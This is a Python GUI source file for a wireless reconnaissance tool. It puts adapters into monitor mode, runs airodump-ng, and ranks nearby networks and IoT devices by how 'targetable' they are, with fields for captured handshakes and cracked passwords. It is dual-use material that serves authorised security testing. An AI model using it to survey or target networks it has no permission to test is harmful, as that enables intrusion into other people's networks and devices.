import customtkinter as ctk
import threading
import time
import subprocess
import shutil
import os
import csv
import re
import math
from pathlib import Path
from tkinter import messagebox

from usb_network_scan import get_interface_mode, get_usable_network_interfaces

ctk.set_appearance_mode("dark")
ctk.set_default_color_theme("green")

WINDOW_W = 1100
WINDOW_H = 720
ACCENT = "#00ff41"
DIM = "#0a0a0a"
PANEL = "#0d1110"
BORDER = "#1a3322"

# ─── Real scan data (populated by airodump parser) ────────────────────────────

REAL_NETWORKS = []   # populated during scan
REAL_DEVICES = []    # populated during scan
SCAN_CSV_PATH = "/tmp/netscan-01.csv"
SCAN_CSV_PREFIX = "/tmp/netscan"
DEFAULT_OUI_CSV = Path(__file__).resolve().parent / "mac-vendors.csv"
LEGACY_OUI_TXT = Path(__file__).resolve().parent / "oui_map.txt"
airodump_proc = None  # global ref so stop_scan can kill it


def load_oui_map(path=None):
    """Load MAC OUI prefixes from the vendor CSV and fall back to the legacy TXT file."""
    file_path = Path(path) if path else (DEFAULT_OUI_CSV if DEFAULT_OUI_CSV.exists() else LEGACY_OUI_TXT)
    lookup = {}

    try:
        with open(file_path, "r", encoding="utf-8", errors="ignore", newline="") as handle:
            if file_path.suffix.lower() == ".csv":
                reader = csv.DictReader(handle)
                for row in reader:
                    prefix = (row.get("Mac Prefix") or "").strip()
                    vendor = (row.get("Vendor Name") or "").strip()
                    if prefix and vendor:
                        lookup[prefix.upper().replace("-", ":")] = vendor.strip()
            else:
                for raw_line in handle:
                    line = raw_line.strip()
                    if not line or line.startswith("#"):
                        continue
                    parts = line.split(None, 1)
                    if len(parts) != 2:
                        continue
                    prefix, vendor = parts
                    lookup[prefix.upper().replace("-", ":")] = vendor.strip()
    except FileNotFoundError:
        return {}
    return lookup


# ─── Vulnerability scoring helper ─────────────────────────────────────────────

def score_vuln(net):
    """Score a network's vulnerability based on real attributes and connected-device risk."""
    score = 0
    sec = net.get("security", "")
    if "WEP" in sec:
        return "High"
    if "Enterprise" in sec or "802.1X" in sec or "EAP" in sec:
        score -= 2
    if "WPA3" in sec:
        score -= 1
    if "WPA2" in sec and "CCMP" in sec:
        score += 1
    if net.get("clients", 0) > 0:
        score += 1
    if net.get("signal", -100) > -60:
        score += 1
    if "PSK" in sec or "Personal" in sec:
        score += 1

    targetable = int(net.get("targetable_devices", 0))
    if targetable >= 4:
        score += 3
    elif targetable >= 2:
        score += 2
    elif targetable == 1:
        score += 1

    if targetable == 0 and net.get("clients", 0) > 0:
        score -= 1

    if score <= 0:
        return "Very Low"
    if score >= 4:
        return "High"
    elif score >= 2:
        return "Medium"
    elif score >= 1:
        return "Low"
    return "Very Low"


def score_device_vuln(dev):
    """Score a device's vulnerability based on its likely type and behavior."""
    dev_type = (dev.get("type") or "Unknown").lower()
    score = 0

    if dev.get("handshake"):
        score += 4
    if dev.get("pmf"):
        score -= 2
    if dev.get("active") == "Active":
        score += 1

    if any(token in dev_type for token in ["camera", "iot", "appliance", "fridge", "printer", "speaker", "tv", "streaming", "security cam"]):
        score += 3
    elif any(token in dev_type for token in ["phone", "computer", "laptop", "desktop", "tablet", "macbook", "windows"]):
        score -= 2

    if dev.get("manufacturer") and isinstance(dev.get("manufacturer"), str):
        vendor = dev["manufacturer"].lower()
        if any(token in vendor for token in ["tplink", "netgear", "espressif", "xiaomi", "sonoff", "blink"]):
            score += 2

    if score >= 4:
        return "High"
    if score >= 2:
        return "Medium"
    if score >= 0:
        return "Low"
    return "Very Low"


# ─── airodump CSV parser ───────────────────────────────────────────────────────

def parse_airodump_csv(csv_path):
    """Parse airodump-ng CSV output into networks + devices lists."""
    networks = []
    devices = []

    if not os.path.exists(csv_path):
        return networks, devices

    try:
        with open(csv_path, "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()
    except Exception:
        return networks, devices

    # airodump CSV has two sections separated by a blank line
    # Section 1: APs (BSSID, First time, Last time, channel, Speed, Privacy, Cipher, Authentication, Power, # beacons, # IV, LAN IP, ID-length, ESSID, Key)
    # Section 2: Clients (Station MAC, First time, Last time, Power, # packets, BSSID, Probed ESSIDs)

    sections = content.split("\n\n")
    if len(sections) < 1:
        return networks, devices

    # ── Parse APs (section 1) ──
    ap_lines = sections[0].strip().splitlines()
    if len(ap_lines) < 2:
        return networks, devices

    # Find header line to determine column positions
    header_line = ap_lines[0]
    headers = [h.strip() for h in header_line.split(",")]

    # Map column indices
    try:
        bssid_idx = headers.index("BSSID")
        channel_idx = headers.index("channel")
        privacy_idx = headers.index("Privacy")
        cipher_idx = headers.index("Cipher")
        power_idx = headers.index("Power")
        essid_idx = headers.index("ESSID")
        # Optional columns
        try:
            auth_idx = headers.index("Authentication")
        except ValueError:
            auth_idx = -1
        try:
            iv_idx = headers.index("# IV")
        except ValueError:
            iv_idx = -1
    except ValueError:
        # Header format mismatch, try positional parsing
        return networks, devices

    for line in ap_lines[2:]:  # skip header + separator
        if not line.strip():
            continue
        cols = [c.strip() for c in line.split(",")]
        if len(cols) <= max(bssid_idx, channel_idx, essid_idx):
            continue

        bssid = cols[bssid_idx]
        if bssid == "BSSID" or not bssid:
            continue

        try:
            channel = int(cols[channel_idx]) if cols[channel_idx].isdigit() else 1
        except ValueError:
            channel = 1

        try:
            signal = int(cols[power_idx]) if cols[power_idx] else -100
        except ValueError:
            signal = -100

        essid = cols[essid_idx] if essid_idx < len(cols) else "<hidden>"
        if not essid:
            essid = "<hidden>"

        privacy = cols[privacy_idx] if privacy_idx < len(cols) else "Unknown"
        cipher = cols[cipher_idx] if cipher_idx < len(cols) else ""
        auth = cols[auth_idx] if auth_idx < len(cols) and auth_idx >= 0 else ""

        security = privacy
        if cipher and cipher != "0":
            security = f"{privacy} ({cipher})"

        networks.append({
            "ssid": essid,
            "bssid": bssid,
            "channel": channel,
            "signal": signal,
            "security": security,
            "clients": 0,  # counted below
            "vuln": "Medium",  # scored later
            "handshake": False,
            "cracked": False,
            "password": None,
            "extender": None,
            "raw_privacy": privacy,
            "raw_cipher": cipher,
            "raw_auth": auth,
        })

    # ── Parse Clients (section 2) ──
    if len(sections) >= 2:
        client_lines = sections[1].strip().splitlines()
        if len(client_lines) >= 2:
            client_header = client_lines[0]
            client_headers = [h.strip() for h in client_header.split(",")]

            try:
                station_idx = client_headers.index("Station MAC")
                c_bssid_idx = client_headers.index("BSSID")
                c_power_idx = client_headers.index("# packets")
                probed_idx = client_headers.index("Probed ESSIDs")
            except ValueError:
                # Fallback: positional
                station_idx = 0
                c_bssid_idx = 5
                c_power_idx = 4
                probed_idx = 6

            bssid_to_network = {n["bssid"]: n for n in networks}
            seen_macs = set()

            for line in client_lines[2:]:
                if not line.strip():
                    continue
                cols = [c.strip() for c in line.split(",")]
                if len(cols) <= max(station_idx, c_bssid_idx):
                    continue

                mac = cols[station_idx]
                if mac == "Station MAC" or not mac or mac in seen_macs:
                    continue
                seen_macs.add(mac)

                c_bssid = cols[c_bssid_idx] if c_bssid_idx < len(cols) else "(not associated)"
                try:
                    pkts = int(cols[c_power_idx]) if c_power_idx < len(cols) and cols[c_power_idx].isdigit() else 0
                except ValueError:
                    pkts = 0

                probed = cols[probed_idx] if probed_idx < len(cols) else ""

                # Count client per network
                if c_bssid in bssid_to_network:
                    bssid_to_network[c_bssid]["clients"] += 1
                    network_name = bssid_to_network[c_bssid]["ssid"]
                elif probed:
                    network_name = probed
                    # Find network by probed ESSID
                    for n in networks:
                        if n["ssid"] == probed:
                            c_bssid = n["bssid"]
                            n["clients"] += 1
                            break
                else:
                    network_name = "(unknown)"

                # Guess device type from MAC OUI and vendor patterns loaded from oui_map.txt.
                dev_type = "Unknown"
                manufacturer = "Unknown"
                normalized_mac = mac.upper().replace("-", ":")
                oui_map = load_oui_map()
                for prefix, vendor in sorted(oui_map.items(), key=lambda kv: len(kv[0]), reverse=True):
                    if normalized_mac.startswith(prefix):
                        manufacturer = vendor
                        break

                if manufacturer in {"Apple", "Samsung", "Google"}:
                    dev_type = "Phone"
                elif manufacturer in {"Dell", "Lenovo", "Intel", "HP", "Asus", "Acer", "Microsoft"}:
                    dev_type = "Computer"
                elif manufacturer == "Raspberry Pi":
                    dev_type = "IoT Device"
                elif manufacturer == "Blink":
                    dev_type = "Security Cam"
                elif manufacturer == "Roku":
                    dev_type = "Streaming Device"
                elif manufacturer in {"TP-Link", "Netgear", "Cisco"}:
                    dev_type = "IoT Device"
                else:
                    dev_type = "Unknown Device"

                if probed.lower().find("camera") != -1 or "cam" in probed.lower():
                    dev_type = "Security Cam"
                elif probed.lower().find("fridge") != -1 or probed.lower().find("refrigerator") != -1:
                    dev_type = "Home Appliance"
                elif probed.lower().find("printer") != -1:
                    dev_type = "Printer"
                elif probed.lower().find("speaker") != -1 or probed.lower().find("tv") != -1:
                    dev_type = "Smart TV / Speaker"

                targetability = "Low"
                if any(token in dev_type.lower() for token in ["camera", "iot", "appliance", "printer", "speaker", "tv", "streaming", "security cam"]):
                    targetability = "High"
                elif any(token in dev_type.lower() for token in ["phone", "computer", "tablet", "laptop", "desktop"]):
                    targetability = "Low"

                devices.append({
                    "mac": mac,
                    "ip": "0.0.0.0",
                    "manufacturer": manufacturer,
                    "type": dev_type,
                    "targetability": targetability,
                    "active": "Active" if pkts > 10 else "Idle",
                    "vuln": "Medium",
                    "network": network_name,
                    "bssid": c_bssid,
                    "pmf": False,  # can't detect from CSV alone
                    "handshake": False,
                    "packets": pkts,
                })

    # Score vulnerabilities
    by_bssid = {n["bssid"]: n for n in networks}
    for d in devices:
        bssid = d.get("bssid")
        if not bssid or bssid not in by_bssid:
            continue
        targetability = d.get("targetability", "Low")
        if targetability == "High":
            by_bssid[bssid]["targetable_devices"] = by_bssid[bssid].get("targetable_devices", 0) + 1
            by_bssid[bssid]["risky_devices"] = by_bssid[bssid].get("risky_devices", [])
            by_bssid[bssid]["risky_devices"].append(d.get("type", "Unknown Device"))

    for n in networks:
        n.setdefault("targetable_devices", 0)
        n.setdefault("risky_devices", [])
        n["vuln"] = score_vuln(n)
    for d in devices:
        d["vuln"] = score_device_vuln(d)

    return networks, devices


# ─── Main App ──────────────────────────────────────────────────────────────────

class NetScanApp(ctk.CTk):
    def __init__(self):
        super().__init__()
        self.title("NetScan // WLAN Recon & Capture")
        self.geometry(f"{WINDOW_W}x{WINDOW_H}")
        self.minsize(WINDOW_W, WINDOW_H)
        self.configure(fg_color=DIM)

        self.scanning = False
        self.scan_thread = None
        self.scan_start_time = 0
        self.selected_interfaces = []
        self.current_page = "home"
        self.scan_complete = False
        self.scan_networks_found = 0
        self.scan_devices_found = 0
        self.scan_packets = 0
        self.scan_popup_active = False
        self._hud_timer_id = None
        self._scan_poll_id = None
        self._iface_status_timer_id = None
        self._last_interface_status = None
        self.monitor_interfaces = {}
        self.airodump_proc = None
        self.real_networks = []
        self.real_devices = []
        self._chip_modal = None
        self._interface_state_cache = {}
        self._interface_status_worker_running = False
        self._monitor_action_running = False
        self._start_scan_after_monitor = False

        self.build_gui()
        self._start_interface_status_poll()
        self.show_home()

    # ─── airmon-ng helpers ────────────────────────────────────────────────────

    def _check_airmon(self):
        return shutil.which("airmon-ng") is not None

    def _check_airodump(self):
        return shutil.which("airodump-ng") is not None

    def _check_aireplay(self):
        return shutil.which("aireplay-ng") is not None

    def _is_interface_monitor_mode(self, iface_name):
        try:
            result = subprocess.run(["iw", "dev", iface_name, "info"], capture_output=True, text=True, timeout=10)
            if result.returncode != 0:
                return False
            for line in result.stdout.splitlines():
                parts = line.strip().split(maxsplit=1)
                if len(parts) == 2 and parts[0].lower() == "type":
                    return parts[1].strip().lower() == "monitor"
        except Exception:
            pass
        return False

    def _sync_selected_interfaces(self):
        try:
            detected = self.get_detected_interfaces()
        except RuntimeError:
            return

        active = {iface["name"]: iface for iface in detected}
        self.selected_interfaces = [iface for iface in self.selected_interfaces if iface["name"] in active]

        for iface in detected:
            iface_name = iface["name"]
            mode = (iface.get("mode") or "").lower()
            if mode == "monitor":
                self.monitor_interfaces.setdefault(iface_name, {"original": iface_name, "monitor": iface_name})

        for iface_name in list(active.keys()):
            if iface_name in self.monitor_interfaces:
                continue
            current_mode = active[iface_name].get("mode", "").lower()
            if current_mode == "monitor":
                self.monitor_interfaces[iface_name] = {"original": iface_name, "monitor": iface_name}

        for iface_name in list(self.monitor_interfaces.keys()):
            if iface_name not in active:
                del self.monitor_interfaces[iface_name]
                continue
            monitor_name = self.monitor_interfaces[iface_name].get("monitor")
            if monitor_name and not self._is_interface_monitor_mode(monitor_name):
                if self._is_interface_monitor_mode(iface_name):
                    self.monitor_interfaces[iface_name] = {"original": iface_name, "monitor": iface_name}
                else:
                    del self.monitor_interfaces[iface_name]

        for iface in list(self.selected_interfaces):
            iface_name = iface["name"]
            if iface_name in self.monitor_interfaces:
                continue
            if self._is_interface_monitor_mode(iface_name):
                self.monitor_interfaces[iface_name] = {"original": iface_name, "monitor": iface_name}

        # Keep monitor state aligned to the actual adapter state so stale UI never lingers.
        for iface_name in list(self.monitor_interfaces.keys()):
            monitor_name = self.monitor_interfaces[iface_name].get("monitor")
            if monitor_name and not self._is_interface_monitor_mode(monitor_name):
                if self._is_interface_monitor_mode(iface_name):
                    self.monitor_interfaces[iface_name] = {"original": iface_name, "monitor": iface_name}
                else:
                    del self.monitor_interfaces[iface_name]
    def _run_airmon_check(self):
        try:
            result = subprocess.run(["airmon-ng", "check"], capture_output=True, text=True, timeout=15)
            output = result.stdout + result.stderr
            processes = []
            lines = output.splitlines()
            capture = False
            for line in lines:
                line = line.strip()
                if "PID" in line and "Name" in line:
                    capture = True
                    continue
                if capture and line:
                    parts = line.split(None, 1)
                    if len(parts) == 2 and parts[0].isdigit():
                        processes.append(parts[1])
            return processes, output
        except Exception as e:
            return [], str(e)

    def _run_airmon_check_kill(self):
        try:
            result = subprocess.run(["airmon-ng", "check", "kill"], capture_output=True, text=True, timeout=15)
            return result.stdout + result.stderr
        except Exception as e:
            return str(e)

    def _get_monitor_interface_name(self, original_iface):
        """Resolve the current monitor interface for an original adapter."""
        try:
            result = subprocess.run(["iw", "dev"], capture_output=True, text=True, timeout=10)
            if result.returncode != 0:
                return f"{original_iface}mon"

            current = None
            for line in result.stdout.splitlines():
                s = line.strip()
                if not s:
                    continue
                if s.startswith("Interface"):
                    current = s.split()[-1]
                    continue
                if current and s.startswith("type"):
                    mode = s.split()[-1]
                    if mode.lower() == "monitor":
                        if current.startswith(original_iface) or current == f"{original_iface}mon":
                            return current
            # common naming conventions
            for suffix in ("mon", "-mon"):
                candidate = f"{original_iface}{suffix}"
                try:
                    subtype = subprocess.run(["iw", "dev", candidate, "info"], capture_output=True, text=True, timeout=5)
                    if subtype.returncode == 0 and "type\tmonitor" in subtype.stdout.lower():
                        return candidate
                except Exception:
                    pass
        except Exception:
            pass
        return f"{original_iface}mon"

    def _find_monitor_name_from_output(self, original_iface, output):
        patterns = [
            rf"(?:interface|monitor)\s+([A-Za-z0-9:_.-]+)\s+renamed\s+to\s+([A-Za-z0-9:_.-]+)",
            rf"monitor mode enabled on\s+([A-Za-z0-9:_.-]+)",
            rf"using\s+([A-Za-z0-9:_.-]+)\s+for\s+monitor",
            rf"({re.escape(original_iface)}(?:mon|-mon|_mon))",
        ]
        for pattern in patterns:
            match = re.search(pattern, output, re.IGNORECASE)
            if match:
                if len(match.groups()) == 2:
                    return match.group(2)
                return match.group(1)
        return None

    def _verify_interface_mode(self, iface_name, expected_mode):
        if not iface_name:
            return False
        try:
            result = subprocess.run(["iw", "dev", iface_name, "info"], capture_output=True, text=True, timeout=10)
            if result.returncode != 0:
                return False
            for line in result.stdout.splitlines():
                parts = line.strip().split(maxsplit=1)
                if len(parts) == 2 and parts[0].lower() == "type":
                    return parts[1].strip().lower() == expected_mode.lower()
        except Exception:
            pass
        return False

    def _set_interface_managed_fallback(self, iface_name):
        if not iface_name:
            return False
        if not os.path.exists(f"/sys/class/net/{iface_name}"):
            return False
        try:
            subprocess.run(["ip", "link", "set", iface_name, "down"], capture_output=True, text=True, timeout=10)
            subprocess.run(["iw", "dev", iface_name, "set", "type", "managed"], capture_output=True, text=True, timeout=10)
            subprocess.run(["ip", "link", "set", iface_name, "up"], capture_output=True, text=True, timeout=10)
        except Exception:
            return False
        return self._verify_interface_mode(iface_name, "managed")

    # ─── GUI build ─────────────────────────────────────────────────────────────

    def build_gui(self):
        header = ctk.CTkFrame(self, height=60, fg_color=PANEL, corner_radius=0)
        header.pack(fill="x", side="top")
        header.pack_propagate(False)

        ctk.CTkLabel(header, text="▶ NETSCAN", font=("Consolas", 22, "bold"), text_color=ACCENT).pack(side="left", padx=20, pady=12)

        self.iface_label = ctk.CTkLabel(header, text="", font=("Consolas", 12), text_color="#888")
        self.iface_label.pack(side="left", padx=20)

        self.interface_actions = ctk.CTkFrame(header, fg_color="transparent")
        self.interface_actions.pack(side="left", padx=4)

        self.status_label = ctk.CTkLabel(header, text="● IDLE", font=("Consolas", 13), text_color=ACCENT)
        self.status_label.pack(side="right", padx=20)

        body = ctk.CTkFrame(self, fg_color="transparent")
        body.pack(fill="both", expand=True)

        self.content = ctk.CTkFrame(body, fg_color=PANEL, corner_radius=8)
        self.content.pack(side="left", fill="both", expand=True, padx=(10, 5), pady=10)

        self.detail = ctk.CTkFrame(body, width=320, fg_color=PANEL, corner_radius=8)
        self.detail.pack(side="right", fill="y", padx=(5, 10), pady=10)
        self.detail.pack_propagate(False)

        ctk.CTkLabel(self.detail, text="┌─ DETAILS ─┐", font=("Consolas", 14, "bold"), text_color=ACCENT).pack(pady=(15, 5))

        self.detail_text = ctk.CTkTextbox(self.detail, font=("Consolas", 11), fg_color=DIM, text_color=ACCENT, wrap="word")
        self.detail_text.pack(fill="both", expand=True, padx=10, pady=(0, 10))
        self.detail_text.bind("<Key>", lambda event: "break")

        nav = ctk.CTkFrame(self, height=55, fg_color=PANEL, corner_radius=0)
        nav.pack(fill="x", side="bottom")
        nav.pack_propagate(False)

        self.btn_select_chip = ctk.CTkButton(nav, text="🔌 SELECT CHIP", width=180, height=35, font=("Consolas", 13, "bold"), fg_color=BORDER, text_color=ACCENT, hover_color="#1a4d2e", command=self.open_interface_modal)
        self.btn_select_chip.pack(side="left", padx=15, pady=10)

        self.btn_refresh_chips = ctk.CTkButton(nav, text="⟳ REFRESH CHIPS", width=170, height=35, font=("Consolas", 12, "bold"), fg_color=BORDER, text_color=ACCENT, hover_color="#1a4d2e", command=self.refresh_available_chips)
        self.btn_refresh_chips.pack(side="left", padx=5, pady=10)

        self.btn_scan = ctk.CTkButton(nav, text="▶ START SCAN", width=160, height=35, font=("Consolas", 13, "bold"), fg_color=BORDER, text_color=ACCENT, hover_color="#1a4d2e", command=self.toggle_scan)
        self.btn_scan.pack(side="left", padx=5, pady=10)

        self.btn_networks = ctk.CTkButton(nav, text="📡 NETWORKS", width=140, height=35, font=("Consolas", 12, "bold"), fg_color=BORDER, text_color=ACCENT, hover_color="#1a4d2e", command=lambda: self.switch_page("networks"))
        self.btn_networks.pack(side="left", padx=5, pady=10)

        self.btn_devices = ctk.CTkButton(nav, text="📱 DEVICES", width=140, height=35, font=("Consolas", 12, "bold"), fg_color=BORDER, text_color=ACCENT, hover_color="#1a4d2e", command=lambda: self.switch_page("devices"))
        self.btn_devices.pack(side="left", padx=5, pady=10)

        self.btn_captures = ctk.CTkButton(nav, text="💾 CAPTURES", width=140, height=35, font=("Consolas", 12, "bold"), fg_color=BORDER, text_color=ACCENT, hover_color="#1a4d2e", command=lambda: self.switch_page("captures"))
        self.btn_captures.pack(side="left", padx=5, pady=10)

        self.btn_test = ctk.CTkButton(nav, text="🧪 TEST", width=110, height=35, font=("Consolas", 12, "bold"), fg_color=BORDER, text_color=ACCENT, hover_color="#1a4d2e", command=lambda: self.switch_page("test"))
        self.btn_test.pack(side="left", padx=5, pady=10)

    # ─── Monitor mode logic ────────────────────────────────────────────────────

    def initialize_monitor_mode(self, iface, start_scan_after=False):
        iface_name = iface["name"]
        self._start_scan_after_monitor = bool(start_scan_after)
        if not self._check_airmon():
            messagebox.showerror("airmon-ng Not Found", "Install: sudo apt install aircrack-ng", parent=self)
            return

        self.detail_text.delete("0.0", "end")
        self.detail_text.insert("0.0", f"┌─ ENABLING MONITOR MODE: {iface_name} ─┐\n\n")
        self.detail_text.insert("end", f"Running: airmon-ng start {iface_name}\n")

        threading.Thread(target=self._initialize_monitor_mode_worker, args=(iface_name,), daemon=True).start()

    @staticmethod
    def _decode_subprocess_output(value):
        if value is None:
            return ""
        if isinstance(value, bytes):
            return value.decode("utf-8", errors="replace")
        return str(value)

    def _initialize_monitor_mode_worker(self, iface_name):
        try:
            result = subprocess.run(["airmon-ng", "start", iface_name], capture_output=True, timeout=30)
            output = self._decode_subprocess_output(result.stdout) + self._decode_subprocess_output(result.stderr)
            returncode = result.returncode
        except subprocess.TimeoutExpired as exc:
            output = self._decode_subprocess_output(exc.stdout) + self._decode_subprocess_output(exc.stderr)
            output += "\n[NOTICE] airmon-ng timed out; verifying interface state before failing.\n"
            returncode = -1
        except Exception as exc:
            output = ""
            returncode = -1
            self.after(0, lambda: self._handle_monitor_mode_result(iface_name, output, returncode, str(exc)))
            return

        self.after(0, lambda: self._handle_monitor_mode_result(iface_name, output, returncode, None))

    def _handle_monitor_mode_result(self, iface_name, output, returncode, error_text):
        if error_text:
            self.detail_text.insert("end", f"\n⚠ Error: {error_text}\n")
            return

        self.detail_text.insert("end", f"\n{output}\n")

        if returncode != 0:
            actual_monitor_name = self._get_monitor_interface_name(iface_name)
            if not actual_monitor_name or not self._is_interface_monitor_mode(actual_monitor_name):
                self.detail_text.insert("end", "\n⚠ airmon-ng failed to enable monitor mode.\n")
                self._start_scan_after_monitor = False
                return

        self.detail_text.insert("end", "\n─ Checking for interfering processes... ─\n")
        processes, _ = self._run_airmon_check()
        if processes:
            self.detail_text.insert("end", f"Found {len(processes)} interfering process(es):\n")
            for p in processes:
                self.detail_text.insert("end", f"  • {p}\n")
            try:
                answer = messagebox.askyesno(
                    "Interfering Processes Detected",
                    "\n".join([
                        f"airmon-ng found {len(processes)} process(es):",
                        *[f"  • {p}" for p in processes],
                        "",
                        "Run 'airmon-ng check kill' to stop them?",
                        "",
                        "WARNING: Your internet connection may drop.",
                    ]),
                    parent=self,
                )
            except Exception:
                answer = False
            if answer:
                kill_output = self._run_airmon_check_kill()
                self.detail_text.insert("end", f"\n{kill_output}\n✓ Processes killed.\n")
            else:
                self.detail_text.insert("end", "\n⚠ Skipped. Scan may not work correctly.\n")
        else:
            self.detail_text.insert("end", "✓ No interfering processes found.\n")

        monitor_name = self._find_monitor_name_from_output(iface_name, output) or self._get_monitor_interface_name(iface_name)
        if not monitor_name:
            monitor_name = f"{iface_name}mon"

        if not self._is_interface_monitor_mode(monitor_name):
            if monitor_name != iface_name and self._is_interface_monitor_mode(iface_name):
                monitor_name = iface_name
            elif not self._is_interface_monitor_mode(iface_name):
                self.detail_text.insert("end", f"\n⚠ Monitor mode not detected on {monitor_name}.\n")
                return

        self.monitor_interfaces[iface_name] = {"original": iface_name, "monitor": monitor_name}
        self.detail_text.insert("end", f"\n✓ Monitor mode enabled on {monitor_name}\n")
        self.update_interface_display()

        if getattr(self, "_start_scan_after_monitor", False):
            self._start_scan_after_monitor = False
            self.detail_text.insert("end", "\n✓ Starting scan automatically...\n")
            self.after_idle(self.start_scan)

    def stop_monitor_mode(self, iface):
        if self._monitor_action_running:
            return
        iface_name = iface["name"]
        mon_info = self.monitor_interfaces.get(iface_name)
        if not mon_info:
            cached_mode = self._interface_state_cache.get(iface_name)
            if cached_mode == "monitor":
                mon_info = {"original": iface_name, "monitor": iface_name}
                self.monitor_interfaces[iface_name] = mon_info
            else:
                return

        monitor_name = mon_info["monitor"]
        original_name = mon_info["original"]
        self._monitor_action_running = True

        self.detail_text.delete("0.0", "end")
        self.detail_text.insert("0.0", f"┌─ DISABLING MONITOR MODE: {monitor_name} ─┐\n\n")
        self.detail_text.insert("end", "Stopping monitor interface in the background...\n")

        threading.Thread(
            target=self._stop_monitor_mode_worker,
            args=(iface_name, monitor_name, original_name),
            daemon=True,
        ).start()

    def _stop_monitor_mode_worker(self, iface_name, monitor_name, original_name):
        output_lines = []
        success = False
        successful_iface = None

        try:
            if getattr(self, "airodump_proc", None) is not None:
                self._stop_airodump()

            result = subprocess.run(
                ["airmon-ng", "stop", monitor_name],
                capture_output=True,
                text=True,
                timeout=15,
            )
            output_lines.append((result.stdout or "") + (result.stderr or ""))
        except Exception as exc:
            output_lines.append(f"Error running airmon-ng: {exc}\n")

        candidates = []
        for name in (monitor_name, original_name, iface_name):
            if name and name not in candidates:
                candidates.append(name)

        for candidate in candidates:
            if self._verify_interface_mode(candidate, "managed"):
                success = True
                successful_iface = candidate
                break

        if not success:
            for candidate in candidates:
                if self._set_interface_managed_fallback(candidate):
                    success = True
                    successful_iface = candidate
                    break

        self.after(
            0,
            lambda: self._handle_stop_monitor_mode_result(
                iface_name,
                monitor_name,
                original_name,
                "".join(output_lines),
                success,
                successful_iface,
            ),
        )

    def _handle_stop_monitor_mode_result(self, iface_name, monitor_name, original_name, output, success, successful_iface):
        self._monitor_action_running = False
        self.detail_text.insert("end", f"{output}\n")

        if not success:
            self.detail_text.insert(
                "end",
                f"\n⚠ Failed to disable monitor mode on {monitor_name}.\n"
                "Neither airmon-ng nor the direct iw fallback verified managed mode.\n",
            )
            self.update_interface_display()
            return

        for key in (iface_name, monitor_name, original_name, successful_iface):
            if key:
                self.monitor_interfaces.pop(key, None)
                self._interface_state_cache[key] = "managed"

        self._last_interface_status = None
        self.detail_text.insert("end", f"\n✓ {successful_iface or original_name} restored to managed mode.\n")
        self.update_interface_display()

        try:
            subprocess.run(["systemctl", "start", "NetworkManager"], timeout=5, capture_output=True, text=True)
            self.detail_text.insert("end", "\n✓ NetworkManager restarted.\n")
        except Exception:
            pass

    # ─── Scan logic (REAL airodump) ────────────────────────────────────────────

    def _get_scan_interface(self):
        """Pick the best interface for scanning: prefer monitor-mode iface."""
        if self.selected_interfaces:
            for iface in self.selected_interfaces:
                if iface["name"] in self.monitor_interfaces:
                    return self.monitor_interfaces[iface["name"]]["monitor"]
            return self.selected_interfaces[0]["name"]
        return None

    def _start_airodump(self, iface_name):
        """Launch airodump-ng as subprocess, output to CSV."""
        # Clean up old CSV files
        for f in os.listdir("/tmp"):
            if f.startswith("netscan"):
                try:
                    os.remove(f"/tmp/{f}")
                except Exception:
                    pass

        cmd = f"airodump-ng -w {SCAN_CSV_PREFIX} --output-format csv {iface_name}"
        self.airodump_proc = subprocess.Popen(
            cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            preexec_fn=os.setsid
        )
        return self.airodump_proc.poll() is None

    def _stop_airodump(self):
        """Kill airodump-ng process group."""
        if self.airodump_proc and self.airodump_proc.poll() is None:
            try:
                os.killpg(os.getpgid(self.airodump_proc.pid), 15)  # SIGTERM
            except Exception:
                try:
                    self.airodump_proc.kill()
                except Exception:
                    pass
        self.airodump_proc = None

    def _short_cell(self, value, width):
        text = str(value or "").strip()
        if len(text) <= width:
            return text.ljust(width)
        return (text[: max(0, width - 3)] + "...").ljust(width)

    def _refresh_live_scan_view(self):
        if not self.scanning:
            return
        if self.current_page not in {"networks", "devices"}:
            return
        for widget in self.content.winfo_children():
            widget.destroy()
        if self.current_page == "networks":
            self.load_networks_page()
        elif self.current_page == "devices":
            self.load_devices_page()

    def _poll_airodump_data(self):
        """Parse CSV and update real_networks / real_devices."""
        csv_path = SCAN_CSV_PATH
        if not os.path.exists(csv_path):
            # Try numbered variants
            for i in range(1, 20):
                candidate = f"/tmp/netscan-{i:02d}.csv"
                if os.path.exists(candidate):
                    csv_path = candidate
                    break

        networks, devices = parse_airodump_csv(csv_path)
        self.real_networks = networks
        self.real_devices = devices
        self.scan_networks_found = len(networks)
        self.scan_devices_found = len(devices)

        # Count total packets from device packet counts
        total_packets = sum(d.get("packets", 0) for d in devices)
        if total_packets == 0:
            total_packets = sum(d.get("packets", 0) for d in devices)

        # Also count beacons/IVs from networks
        return networks, devices

    def toggle_scan(self):
        if self.scanning:
            self.stop_scan()
        else:
            self.start_scan()

    def show_home(self):
        for widget in self.content.winfo_children():
            widget.destroy()

        self.detail_text.delete("0.0", "end")
        self.detail_text.insert("0.0", "Welcome to NetScan.\n\n")
        self.detail_text.insert("end", "1. Click SELECT CHIP to choose a wireless interface\n")
        self.detail_text.insert("end", "2. Click ENABLE MONITOR on your chip\n")
        self.detail_text.insert("end", "3. Click START SCAN to begin discovery\n")
        self.detail_text.insert("end", "4. Use NETWORKS / DEVICES / CAPTURES to navigate\n\n")

        if self.selected_interfaces:
            self.detail_text.insert("end", f"─ Selected: {', '.join(i['name'] for i in self.selected_interfaces)} ─\n")
        else:
            self.detail_text.insert("end", "─ No interface selected ─\n")

        center = ctk.CTkFrame(self.content, fg_color="transparent")
        center.pack(expand=True)

        ctk.CTkLabel(center, text="▶", font=("Consolas", 72), text_color=ACCENT).pack(pady=(0, 10))
        ctk.CTkLabel(center, text="NETSCAN", font=("Consolas", 48, "bold"), text_color=ACCENT).pack(pady=5)
        ctk.CTkLabel(center, text="WLAN Recon & Capture Framework", font=("Consolas", 16), text_color="#888").pack(pady=(5, 30))

        if not self.selected_interfaces:
            ctk.CTkLabel(center, text="Select a chip to begin", font=("Consolas", 13), text_color="#aaa").pack(pady=(0, 10))
            ctk.CTkButton(center, text="🔌 SELECT CHIP", width=220, height=45, font=("Consolas", 15, "bold"), fg_color=ACCENT, text_color=DIM, hover_color="#00cc33", command=self.open_interface_modal).pack(pady=10)
        else:
            ctk.CTkLabel(center, text=f"Ready — {len(self.selected_interfaces)} chip(s) selected", font=("Consolas", 13), text_color="#aaa").pack(pady=(0, 10))
